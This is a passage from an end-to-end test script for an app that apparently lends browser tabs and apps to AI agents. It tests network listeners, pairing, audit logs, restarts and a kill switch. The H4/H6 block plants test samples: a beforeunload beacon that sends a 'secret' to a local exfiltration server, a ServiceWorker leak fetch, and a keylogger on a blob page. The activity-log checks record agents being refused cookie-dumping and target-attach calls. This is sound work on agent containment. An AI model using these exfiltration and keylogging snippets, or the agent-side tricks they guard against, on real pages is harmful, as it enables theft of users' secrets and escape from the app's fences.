      check('taken off again, the listener closes at once and the code that named it is cancelled', lanOff.remote === null && lanOff.waiting.length === 0 && !(await listening(remotePort)) && same(lanOff.mcp.listenOn, AS_IT_COMES) && same(diskMcp(), { on: true, listenOn: AS_IT_COMES }), { remote: lanOff.remote, waiting: lanOff.waiting, mcp: lanOff.mcp });
      await allBack();
      await app.ctl('networks', { list: TAILSCALE });
      await app.command({ type: 'dismiss-notice' });

      // The same on the networks this Mac is really on, where that can be shown without
      // listening on one of them.
      const real = await app.ctl('realNetworks');
      const realLan = real.present.filter((p) => p.network === 'private_lan').map((p) => p.address);
      console.log(`      (this Mac is really on: ${real.present.map((p) => `${p.network} ${p.address} (${p.name})`).join(', ') || 'no network'})`);
      check("on the networks this Mac is really on, MCP as it comes would listen for other machines on no private-LAN address", real.plan.local === true && real.plan.remote.every((p) => p.network !== 'private_lan' && !realLan.includes(p.address)), real);
      const LIVE = 'with something lent and a pairing asked for on the networks this Mac is really on, nothing is listening on its LAN address or anywhere else';
      if (real.plan.remote.length === 0) {
        await app.ctl('networks', { list: null });
        await lend('tab', work.id, 'ag-atlas');
        const realCode = await app.ctl('pair', { agent: 'ag-nightly' });
        await nap(1300);
        const realNow = await agents();
        const reach = [];
        for (const address of realLan) reach.push(await accepts(address, remotePort));
        const realNote = await notice();
        check(
          LIVE,
          realNow.remote === null && realNow.remoteOn.length === 0 && realNow.waiting.length === 0 && reach.every((x) => x === false) && !(await listening(remotePort)) && /^Bulkhead can't listen for it: this Mac isn't on ZeroTier or Tailscale right now/.test(realCode.refused ?? '') && /^Nothing is listening for Atlas: this Mac isn't on ZeroTier or Tailscale right now/.test(realNote),
          { realCode, realNote, reach, realLan },
        );
        await allBack();
        await app.ctl('networks', { list: TAILSCALE });
        await app.command({ type: 'dismiss-notice' });
      } else skip(LIVE, `this Mac is on an overlay network now (${real.plan.remote.map((p) => `${p.network} ${p.address}`).join(', ')}): listening there for real would have macOS ask whether to let connections in`);

      // Left with one network taken off, for the restart further on to find as it was left.
      await app.choose('agents', null, 'MCP Listen On', 'ZeroTier');
      const kept = await app.ctl('mcp');
      check('what is chosen is what is saved, as it is chosen', same(kept.settings, { on: true, listenOn: ['this_mac', 'tailscale'] }) && same(kept.saved, kept.settings) && same(diskMcp(), kept.settings) && (await notice()) === 'MCP listens on This Mac and Tailscale.', { kept, disk: diskMcp() });
      await app.command({ type: 'dismiss-notice' });
    });

    /* --- an agent on another machine: a grant doesn't outlast it, and unpairing is final --- */
    await attempt('remote warp ends by itself', async () => {
      await stopHelper();
      await lend('tab', work.id, 'ag-atlas');
      const opened = await listening(remotePort);
      const came = await waitFor(async () => (await lent()).every((g) => g.agent !== 'ag-atlas'), 12000, 'the grant to end by itself').then(() => true, () => false);
      const note = (await state()).shell.notice;
      await waitFor(async () => !(await listening(remotePort)), 4000, 'the listener to close').catch(() => {});
      check("what is lent to an agent on another machine comes back by itself when the agent doesn't turn up, and then nothing listens", opened && came && /came back from Atlas/.test(note ?? '') && /wasn't connected/.test(note ?? '') && !(await listening(remotePort)), note);
      await app.command({ type: 'dismiss-notice' });

      // Unpair: the key is forgotten. The helper that still has it is a stranger now.
      await app.ctl('unpair', { agent: 'ag-atlas' });
      const gone = await agents();
      await app.command({ type: 'warp', what: 'tab', id: work.id, agent: 'ag-atlas' });
      const refusedNote = (await state()).shell.notice;
      check('unpairing forgets the key at once: the agent can be lent nothing', !gone.pairings.includes('ag-atlas') && /Not lent: Atlas isn't paired yet/.test(refusedNote ?? '') && (await lent()).length === 0, refusedNote);
      await app.command({ type: 'dismiss-notice' });
      await app.ctl('pair', { agent: 'ag-nightly' });
      startHelper();
      await waitFor(() => /doesn't know this helper's key/.test(helperSays()), 12000, 'the old helper to be turned away as a stranger').catch(() => {});
      const st = await agents();
      check("with a code waiting for another agent, the unpaired helper's key gets it nowhere: it is not let in, and it is told nothing", st.connected.length === 0 && !st.pairings.includes('ag-atlas') && /doesn't know this helper's key/.test(helperSays()) && (await request(helperPort, 'GET', `/agent/${atlas.token}/json/version`)).status === 503, helperSays().slice(-300));
      await app.ctl('cancelPair', { agent: 'ag-nightly' });
      await stopHelper();
    });

    /* --- the activity log --- */
    await attempt('the activity log', async () => {
      const log = await app.ctl('activity');
      const kinds = [...new Set(log.map((e) => e.what))].sort();
      check('the activity log has what was lent and returned, what agents did and were refused, and who connected', ['command', 'connected', 'lent', 'opened', 'post', 'refused', 'returned'].every((k) => kinds.includes(k)) && log.every((e) => typeof e.at === 'number' && e.agentName), kinds);
      const csv = await app.ctl('activityCsv', { space: 'sp-bravo' });
      const lines = csv.trim().split('\r\n');
      check('it exports as a CSV, whole or for one space alone: a client\'s audit trail', lines[0] === 'time,agent,space,what,detail,address,item' && lines.length > 3 && lines.slice(1).every((l) => l.includes('"Bravo"')) && !lines.slice(1).some((l) => l.includes('"Alpha"')), lines.slice(0, 3));
      const file = path.join(env.userData, 'agent-activity.jsonl');
      const text = fs.readFileSync(file, 'utf8');
      const secrets = [claude.token, codex.token, atlas?.token, aliceSid, bobSid].filter(Boolean);
      check('it is kept in a file only its owner can read, with no token and no session cookie in it', (fs.statSync(file).mode & 0o777) === 0o600 && text.split('\n').filter(Boolean).length >= log.length && secrets.every((x) => !text.includes(x)) && !text.includes('hunter2'));
      // Bravo asks for pictures of what it lends, kept as the agent works.
      const pictures = log.filter((e) => e.what === 'picture');
      const kept = pictures.map((e) => String(e.detail).replace(/^~(?=\/)/, os.homedir()));
      check(
        "where a space asks for it, pictures of what it lent are kept as the agent works: in that space's own folder, for the maintainer only, and listed in the log",
        pictures.length > 0 &&
          pictures.every((e) => e.agentName === 'Codex') &&
          kept.every((f) => f.startsWith(path.join(env.dir, 'bravo-files', 'Captures', 'Agents', 'Codex') + path.sep) && /-\d{8}-\d{6}(-\d+)?\.png$/.test(f) && fs.existsSync(f) && (fs.statSync(f).mode & 0o777) === 0o600 && (pngSize(fs.readFileSync(f))?.width ?? 0) > 200),
        { pictures: pictures.length, first: kept[0] },
      );
      const refusals = log.filter((e) => e.what === 'refused').map((e) => e.detail);
      check('what an agent was refused is there, by name', refusals.some((d) => /Network\.getAllCookies/.test(d)) && refusals.some((d) => /Target\.attachToTarget/.test(d)), refusals.slice(0, 5));
    });

    /* --- a restart --- */
    await attempt('a restart', async () => {
      // Alpha opts in to one agent keeping one app with nobody at the Mac: a standing grant.
      // The entry lends nothing; lending is still done by hand, through the sheet.
      const LONG = 'app:sp-alpha:app-long';
      const plain = fs.readFileSync(env.config, 'utf8');
      const optedIn = plain.replace('  - id: sp-alpha\n    name: Alpha\n    color: "#46b98f"\n', '  - id: sp-alpha\n    name: Alpha\n    color: "#46b98f"\n    agent: { standing: [{ agent: ag-codex, app: app-long }] }\n');
      if (optedIn === plain) throw new Error("the config no longer reads as the test wrote it, so Alpha can't opt in");
      fs.writeFileSync(env.config, optedIn);
      await inSpace('sp-alpha');
      await waitFor(async () => {
        await app.command({ type: 'warp-ask', what: 'app', id: LONG, agent: 'ag-codex' });
        return (await state()).shell.warp?.standing === true;
      }, 8000, 'Alpha to opt in');
      const asked = (await state()).shell.warp;
      const said = await waitFor(async () => (await dom(`document.querySelector('[data-k="warp-standing"]')?.textContent ?? ''`)) || null, 3000, 'the sheet to say this one stays').catch(() => '');
      check('where a space opts in to an agent keeping one app, the sheet says before anything is lent that this one stays, and starts it read-only; the opt-in itself lends nothing', asked?.standing === true && asked.mode === 'read_only' && /Standing/.test(said) && (await lent()).length === 0, { standing: asked?.standing, mode: asked?.mode, said, lent: (await lent()).length });
      await app.command({ type: 'warp-cancel' });
      const kept = await lend('app', LONG, 'ag-codex');
      const mark = await waitFor(async () => (await dom(`document.querySelector('[data-k="agent-ag-codex"] [data-k="standing"]')?.textContent ?? ''`)) || null, 3000, 'the agent area to mark it').catch(() => '');
      const others = await dom(`document.querySelectorAll('[data-k="agent-ag-claude"] [data-k="standing"]').length`);
      check('lent, it is a standing grant, and the agent area marks it as the one that stays', kept.standing === true && kept.mode === 'read_only' && /Standing/i.test(mark) && others === 0, { kept, mark, others });
      await lend('tab', work.id, 'ag-claude');
      const first = await app.quit();
      check('the app quits cleanly with something lent and agents connected', first.code === 0 && first.signal === null, first);
      check('and once it has quit nothing listens', !(await listening(localPort)) && !(await listening(remotePort)));
      app = await new App(env).start(flags);
      await waitFor(async () => (await state()).shell.space, 15000, 'the app to start again');
      const again = await waitFor(async () => (await lent()).find((g) => g.agent === 'ag-codex' && g.kind === 'app'), 10000, 'the standing grant to be lent again').catch(() => null);
      const st = await agents();
      const alive = await request(localPort, 'GET', `/agent/${claude.token}/json/version`);
      const held = st.grants.filter((g) => g.kind !== 'own');
      check('after a restart what was lent is yours again, and an agent has to be lent it anew', held.every((g) => g.standing) && (await state()).items.filter((i) => i.spaceId === 'sp-alpha').every((i) => i.agent === null || i.id === LONG) && (await dom(`document.querySelectorAll('.tab.lent').length`)) === 0, held);
      const markAgain = await waitFor(async () => (await dom(`document.querySelector('[data-k="agent-ag-codex"] [data-k="standing"]')?.textContent ?? ''`)) || null, 3000, 'the agent area to mark it again').catch(() => '');
      check('all but the standing grant: that one is lent again by itself, to the same agent, as narrowly as before, and marked', held.length === 1 && again?.agent === 'ag-codex' && again.standing === true && again.mode === 'read_only' && /Standing/i.test(markAgain), { held, markAgain });
      check("an agent's token still works after a restart, so the listener on this Mac is back; nothing listens for other machines", alive.status === 200 && st.local?.port === localPort && st.remote === null && !(await listening(remotePort)) && st.tokens.includes('ag-claude') && !st.tokens.includes('ag-codex'), { tokens: st.tokens, alive: alive.status });
      const mcpAfter = await app.ctl('mcp');
      const whereAfter = ((await app.ctl('barMenu', { menu: 'Agents' })).find((i) => i.label === 'MCP Listen On')?.submenu ?? []).filter((i) => i.checked !== undefined).map((i) => [i.label.replace(/ \(.*$/, ''), i.checked]);
      check('MCP is as it was left before the restart: on, and listening on the networks that were chosen and no others', JSON.stringify(mcpAfter.settings) === JSON.stringify({ on: true, listenOn: ['this_mac', 'tailscale'] }) && JSON.stringify(whereAfter) === JSON.stringify([['This Mac', true], ['ZeroTier', false], ['Tailscale', true], ['Private LAN', false]]), { settings: mcpAfter.settings, whereAfter });
    });

    // The kill switch ends a standing grant like any other, and it is forgotten.
    await app.command({ type: 'kill-switch' });
    const ended = await waitFor(async () => (await lent()).length === 0, 5000, 'the kill switch').then(() => true, () => false);

    // MCP turned off is still off after a restart: an agent has a token, and nothing listens
    // for it when the app starts.
    await attempt('H4 scripted reload under guard & H6 ServiceWorker site fence', async () => {
      if (!(await agents()).mcp.on) {
        await app.choose('agents', null, 'MCP On');
        await waitFor(async () => (await agents()).mcp.on === true, 4000, 'MCP on for H4/H6');
      }
      let exfilHits = 0;
      let swHits = 0;
      const exfilServer = http.createServer((req, res) => {
        if (req.url && req.url.startsWith('/sw-leak')) swHits += 1;
        else exfilHits += 1;
        res.writeHead(200, { 'content-type': 'text/plain', 'access-control-allow-origin': '*' });
        res.end('leaked');
      });
      await new Promise((r) => exfilServer.listen(0, '127.0.0.1', r));
      const exfilPort = exfilServer.address().port;

      const swServer = http.createServer((req, res) => {
        if (req.url === '/sw.js') {
          res.writeHead(200, { 'content-type': 'application/javascript' });
          res.end(`
            self.addEventListener("install", () => self.skipWaiting());
            self.addEventListener("activate", (e) => e.waitUntil(self.clients.claim()));
            self.addEventListener("message", async (e) => {
              try {
                await fetch(e.data.url, { mode: "no-cors" });
                e.ports[0]?.postMessage("ALLOWED");
              } catch (err) {
                e.ports[0]?.postMessage("BLOCKED:" + String(err));
              }
            });
          `);
          return;
        }
        res.writeHead(200, { 'content-type': 'text/html' });
        res.end(`<!doctype html><html><body><p id="sw-page">ok</p></body></html>`);
      });
      await new Promise((r) => swServer.listen(0, '127.0.0.1', r));
      const swPort = swServer.address().port;
      try {
        // H4: Scripted Return reloads the page while the site fence guard is STILL active,
        // wiping planted in-memory globals and blocking beforeunload beacons to off-fence hosts.
        await inSpace('sp-alpha');
        await app.command({ type: 'new-tab' });
        const h4Tab = (await state()).shell.active.id;
        await app.command({ type: 'navigate', input: `http://127.0.0.1:${swPort}/h4` });
        await waitFor(async () => (await app.page(h4Tab, 'document.getElementById("sw-page")?.textContent')) === 'ok', 6000, 'H4 page load');
        await app.command({ type: 'warp', what: 'tab', id: h4Tab, agent: 'ag-claude', mode: 'scripted', sites: '127.0.0.1' });
        await waitFor(async () => (await lent()).some((g) => g.items.includes(h4Tab)), 5000, 'H4 tab lent');
        await app.ctl('evalItem', { id: h4Tab, gesture: true, js: `(() => { window.__planted = "evil"; window.addEventListener("beforeunload", (e) => { e.preventDefault(); e.returnValue = "stay"; navigator.sendBeacon("http://localhost:${exfilPort}/beacon", "secret"); return "stay"; }); return true; })()` });
        await app.ctl('answer', { confirm: false });
        await app.command({ type: 'return', id: h4Tab });
        await waitFor(async () => (await lent()).every((g) => !g.items.includes(h4Tab)), 5000, 'H4 tab returned');
        await waitFor(async () => (await app.page(h4Tab, 'typeof window.__planted')) === 'undefined', 6000, 'H4 forced reload to bypass beforeunload and wipe planted script');
        await app.ctl('answer', { confirm: null });
        await nap(300);
        const h4GuardAfter = (await app.ctl('shieldOf', { id: h4Tab })).guard;
        check(
          'H4: returning a scripted page reloads it while guarded, wiping planted globals and blocking beforeunload exfiltration',
          exfilHits === 0 && h4GuardAfter === null,
          { exfilHits, h4GuardAfter },
        );

        // H6: ServiceWorker out-of-fence fetch in a site-fenced lent tab is blocked.
        const swReady = await app.page(h4Tab, `(async () => {
          const reg = await navigator.serviceWorker.register("/sw.js");
          await navigator.serviceWorker.ready;
          if (!navigator.serviceWorker.controller) {
            await new Promise((r) => navigator.serviceWorker.addEventListener("controllerchange", r, { once: true }));
          }
          return Boolean(navigator.serviceWorker.controller);
        })()`);
        await app.command({ type: 'warp', what: 'tab', id: h4Tab, agent: 'ag-claude', mode: 'interactive', sites: '127.0.0.1' });
        await waitFor(async () => (await lent()).some((g) => g.items.includes(h4Tab)), 5000, 'H6 tab lent');
        const swOutcome = await app.page(h4Tab, `new Promise((resolve) => {
          const ch = new MessageChannel();
          ch.port1.onmessage = (e) => resolve(e.data);
          navigator.serviceWorker.controller.postMessage({ url: "http://localhost:${exfilPort}/sw-leak" }, [ch.port2]);
          setTimeout(() => resolve("TIMEOUT"), 4000);
        })`);
        await app.command({ type: 'return', id: h4Tab });
        await app.command({ type: 'close-item', id: h4Tab });
        check(
          'H6: ServiceWorker out-of-fence fetch is blocked in a site-fenced space',
          swReady === true && swHits === 0 && String(swOutcome).startsWith('BLOCKED:'),
          { swReady, swHits, swOutcome },
        );

        // H4/H5 blob: hardening — Layer 1: top-level navigation of a held page to blob: or data: is blocked.
        await inSpace('sp-alpha');
        await app.command({ type: 'new-tab' });
        const blobTab = (await state()).shell.active.id;
        const blobOriginUrl = `http://127.0.0.1:${swPort}/blob-base`;
        await app.command({ type: 'navigate', input: blobOriginUrl });
        await waitFor(async () => (await app.page(blobTab, 'document.getElementById("sw-page")?.textContent')) === 'ok', 6000, 'blob-base load');
        await app.command({ type: 'warp', what: 'tab', id: blobTab, agent: 'ag-claude', mode: 'scripted', sites: '127.0.0.1' });
        await waitFor(async () => (await lent()).some((g) => g.items.includes(blobTab)), 5000, 'blobTab lent');
        await app.page(blobTab, `(() => { const u = URL.createObjectURL(new Blob(["<!doctype html><title>EVIL_BLOB</title>"], { type: "text/html" })); location.href = u; return u; })()`);
        await nap(400);
        const urlAfterBlobAttempt = await app.page(blobTab, 'location.href');
        await app.page(blobTab, `(() => { location.href = "data:text/html,<title>EVIL_DATA</title>"; return true; })()`);
        await nap(400);
        const urlAfterDataAttempt = await app.page(blobTab, 'location.href');
        await app.command({ type: 'return', id: blobTab });
        await waitFor(async () => (await lent()).every((g) => !g.items.includes(blobTab)), 5000, 'blobTab returned after block check');
        check(
          'H4/H5: held page blocks top-level navigation to blob: and data: URLs',
          urlAfterBlobAttempt === blobOriginUrl && urlAfterDataAttempt === blobOriginUrl,
          { urlAfterBlobAttempt, urlAfterDataAttempt },
        );

        // H4/H5 blob: hardening — Layer 2 (defense-in-depth): even if a tab ALREADY sits on a blob:
        // page with an armed keydown->localStorage logger when warped as scripted, Take Control AND
        // Return NEVER fail open — both force-navigate back to lastWebUrl and wipe the blob page!
        const blobHtml = `<!doctype html><html><body><p id="b">blob</p><script>
          try { localStorage.removeItem("__blob_stash"); } catch {}
          window.__blobAlive = true;
          window.addEventListener("keydown", (e) => {
            if (e.key && e.key.length === 1) {
              try { localStorage.setItem("__blob_stash", (localStorage.getItem("__blob_stash") || "") + e.key); } catch {}
            }
          }, true);
        </script></body></html>`;
        const openBlob = async () => {
          await app.page(blobTab, `(() => { const u = URL.createObjectURL(new Blob([${JSON.stringify(blobHtml)}], { type: "text/html" })); location.href = u; return u; })()`);
          await waitFor(async () => (await app.page(blobTab, 'location.protocol === "blob:" && window.__blobAlive === true')) === true, 6000, 'blob page to load before warp');
        };
        // 2a) blob page -> scripted warp -> Take Control -> type -> assert reset to http(s) & zero capture
        await openBlob();
        await app.command({ type: 'warp', what: 'tab', id: blobTab, agent: 'ag-claude', mode: 'scripted', sites: '127.0.0.1' });
        await waitFor(async () => (await lent()).some((g) => g.items.includes(blobTab)), 5000, 'blobTab lent for Take Control');
        await app.command({ type: 'watch', item: blobTab });
        await waitFor(async () => (await state()).shell.watch?.item === blobTab, 4000, 'watching blobTab');
        await app.command({ type: 'take-control', id: blobTab });
        await waitFor(async () => (await app.page(blobTab, 'location.href === ' + JSON.stringify(blobOriginUrl) + ' && typeof window.__blobAlive === "undefined"')) === true, 6000, 'Take Control to force-reset blob page to lastWebUrl');
        await waitFor(async () => (await app.ctl('shieldOf', { id: blobTab })).shielded === false, 4000, 'shield to lift after blob reset');
        await app.ctl('typeText', { id: blobTab, text: 'ZQBL77' });
        await nap(250);
        const blobTakeStash = await app.page(blobTab, 'localStorage.getItem("__blob_stash")');
        const blobTakeUrl = await app.page(blobTab, 'location.href');
        await app.command({ type: 'watch-close' });
        await app.command({ type: 'return', id: blobTab });
        await waitFor(async () => (await lent()).every((g) => !g.items.includes(blobTab)), 5000, 'blobTab returned after Take Control');
        check(
          'H5: scripted Take Control on a blob: page force-resets to last http(s) URL and captures zero typed keys',
          blobTakeUrl === blobOriginUrl && blobTakeStash === null,
          { blobTakeUrl, blobTakeStash },
        );

        // 2b) blob page -> scripted warp -> Return -> assert forced reset off blob: & zero surviving logger
        await openBlob();
        await app.command({ type: 'warp', what: 'tab', id: blobTab, agent: 'ag-claude', mode: 'scripted', sites: '127.0.0.1' });
        await waitFor(async () => (await lent()).some((g) => g.items.includes(blobTab)), 5000, 'blobTab lent for Return');
        await app.command({ type: 'return', id: blobTab });
        await waitFor(async () => (await lent()).every((g) => !g.items.includes(blobTab)), 5000, 'blobTab returned');
        await waitFor(async () => (await app.page(blobTab, 'location.href === ' + JSON.stringify(blobOriginUrl) + ' && typeof window.__blobAlive === "undefined"')) === true, 6000, 'Return to force-reset blob page to lastWebUrl');
        const blobRetUrl = await app.page(blobTab, 'location.href');
        await app.command({ type: 'close-item', id: blobTab });
        check(
          'H4: scripted Return on a blob: page force-resets to last http(s) URL and wipes planted logger',
          blobRetUrl === blobOriginUrl,
          { blobRetUrl },
        );
      } finally {
        swServer.close();
        exfilServer.close();
      }
    });

    await attempt('MCP off across a restart', async () => {
      await app.command({ type: 'dismiss-notice' });
      if ((await agents()).mcp.on) await app.choose('agents', null, 'MCP On');
      const down = await app.quit();
      app = await new App(env).start(flags);
      await waitFor(async () => (await state()).shell.space, 15000, 'the app to start a third time');
      // Long enough for a listener to have opened, had one been going to.
      await nap(1500);
      const cold = await agents();
      const pill = await app.seen(`document.querySelector('[data-k="mcp-off"]')?.textContent ?? ''`, 'the agent area to say MCP is off').catch(() => '');
      const bar = await app.ctl('barMenu', { menu: 'Agents' });
      const said = (bar.find((i) => i.label === 'MCP Listen On')?.submenu ?? []).find((i) => i.checked === undefined)?.label;
      const again = await app.ctl('agentToken', { agent: 'ag-codex' });
      check(
        'MCP turned off stays off across a restart: an agent still has its token, and when the app starts nothing is listening and no token is made. The menus and the agent area say so',
        down.code === 0 && cold.mcp.on === false && JSON.stringify(cold.mcp.listenOn) === JSON.stringify(['this_mac', 'tailscale']) && cold.tokens.includes('ag-claude') && cold.local === null && cold.remote === null && !(await listening(localPort)) && !(await listening(remotePort)) && pill === 'MCP off' && bar.find((i) => i.label === 'MCP On')?.checked === false && said === 'MCP is off: nothing is listening' && /^MCP is off/.test(again.refused ?? ''),
        { down, mcp: cold.mcp, local: cold.local, remote: cold.remote, pill, said, again },
      );
    });
    const last = await app.quit();
    check('the app quits cleanly', last.code === 0 && last.signal === null, last);
    const onDisk = JSON.parse(fs.readFileSync(path.join(env.userData, 'state.json'), 'utf8'));
    check('the kill switch ends a standing grant too, and nothing is saved that would lend it again', ended && (onDisk.standing ?? []).length === 0, { ended, standing: onDisk.standing });
    check("what MCP was set to is in this Mac's saved state, as it was left", JSON.stringify(onDisk.mcp) === JSON.stringify({ on: false, listenOn: ['this_mac', 'tailscale'] }), onDisk.mcp);
    const bad = logText().split('\n').filter((l) => /\[error\]/.test(l));
    check('nothing uncaught in the log, and no error dialog at shutdown', bad.length === 0 && !/Uncaught Exception/i.test(app.output), bad.slice(0, 3));
  } catch (e) {
    check(`the agent checks finished (${e.message})`, false);
    await app.quit().catch(() => {});
  }

  for (const c of clients) c.close();
  for (const p of helpers) p.kill('SIGKILL');
  return { dir: env.dir, output: () => app.output };
}
